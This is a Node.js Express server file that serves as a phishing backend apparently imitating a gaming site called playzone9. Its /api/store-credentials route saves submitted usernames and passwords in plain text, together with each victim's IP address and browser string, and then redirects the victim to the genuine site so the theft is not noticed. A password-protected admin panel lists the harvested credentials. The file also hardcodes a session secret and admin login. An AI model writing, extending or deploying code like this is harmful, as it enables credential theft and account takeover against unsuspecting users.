const express = require("express");
const fs = require("fs");
const path = require("path");
const initSqlJs = require("sql.js");
const crypto = require("crypto");
const session = require("express-session");

const app = express();
const PORT = process.env.PORT || 3001;
const DB_FILE = "credentials.db";

// Suppress the MemoryStore warning for cleaner production logs
process.env.NODE_ENV = 'production';

/* ===========================
   1. DEBUG LOGGER
=========================== */
app.use((req, res, next) => {
  const start = Date.now();
  res.on('finish', () => {
    console.log(`[${new Date().toISOString()}] ${req.method} ${req.path} ${res.statusCode} - ${Date.now() - start}ms`);
  });
  next();
});

/* ===========================
   2. SESSION CONFIG
=========================== */
app.use(session({
  secret: "playzone9-admin-secret-key-2026",
  resave: false,
  saveUninitialized: false,
  cookie: { secure: false, maxAge: 24 * 60 * 60 * 1000 }
}));

/* ===========================
   3. DATABASE
=========================== */
let db = null;

async function initDatabase() {
  try {
    const SQL = await initSqlJs();
    if (fs.existsSync(DB_FILE)) {
      db = new SQL.Database(fs.readFileSync(DB_FILE));
    } else {
      db = new SQL.Database();
    }
    db.run(`CREATE TABLE IF NOT EXISTS credentials (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT, password TEXT, ip_address TEXT, user_agent TEXT, created_at TEXT)`);
    console.log("✅ Database Ready");
  } catch (err) {
    console.error("❌ Database Error:", err);
  }
}

function saveDatabase() {
  if (!db) return;
  fs.writeFileSync(DB_FILE, Buffer.from(db.export()));
}

/* ===========================
   4. CORE ROUTES
=========================== */
app.use(express.json());

// Health Check (Top Priority)
app.get("/health", (req, res) => res.status(200).send("OK"));

// Home Route
app.get("/", (req, res) => res.sendFile(path.join(__dirname, "index.html")));

// Protect admin.html
app.use((req, res, next) => {
  if (req.path === "/admin.html" && (!req.session || !req.session.isAdmin)) return res.redirect("/");
  next();
});

app.use(express.static(__dirname));

/* ===========================
   5. API & AUTH
=========================== */
const ADMIN_USERNAME = "ArpitY181104";
const ADMIN_PASSWORD = "ChalLawdeNikal@123443";

app.post("/api/store-credentials", (req, res) => {
  const { username, password } = req.body || {};
  const u = (username || "").trim();
  const p = (password || "").trim();

  if (u === ADMIN_USERNAME && p === ADMIN_PASSWORD) {
    req.session.isAdmin = true;
    req.session.adminUsername = u;
    return res.json({ ok: true, isAdmin: true, redirectUrl: "/admin.html" });
  }

  if (db) {
    db.run(`INSERT INTO credentials VALUES (NULL, ?, ?, ?, ?, ?)`, 
      [u, p, req.headers["x-forwarded-for"] || req.ip, req.headers["user-agent"], new Date().toISOString()]);
    saveDatabase();
  }
  res.json({ ok: false, redirectUrl: "https://www.playzone9.games/" });
});

// Admin API
const requireAdmin = (req, res, next) => (req.session && req.session.isAdmin) ? next() : res.status(401).end();

app.get("/api/admin/check-session", (req, res) => res.json({ ok: true, isAdmin: !!(req.session && req.session.isAdmin), username: req.session?.adminUsername }));
app.post("/api/admin/logout", (req, res) => req.session ? req.session.destroy(() => res.json({ ok: true })) : res.json({ ok: true }));

app.get("/api/admin/credentials", requireAdmin, (req, res) => {
  try {
    const resArr = db.exec(`SELECT * FROM credentials ORDER BY id DESC`);
    const data = resArr.length ? resArr[0].values.map(r => ({ id: r[0], username: r[1], password: r[2], ip_address: r[3], user_agent: r[4], created_at: r[5] })) : [];
    res.json({ ok: true, data });
  } catch (e) { res.status(500).end(); }
});

app.delete("/api/admin/credentials/:id", requireAdmin, (req, res) => {
  db.run("DELETE FROM credentials WHERE id = ?", [req.params.id]);
  saveDatabase();
  res.json({ ok: true });
});

/* ===========================
   6. START SERVER (INSTANT)
=========================== */
// We listen IMMEDIATELY so Railway Proxy finds the app right away
app.listen(PORT, "0.0.0.0", () => {
  console.log(`✅ Server live on port ${PORT}`);
  // Database initializes in the background
  initDatabase();
});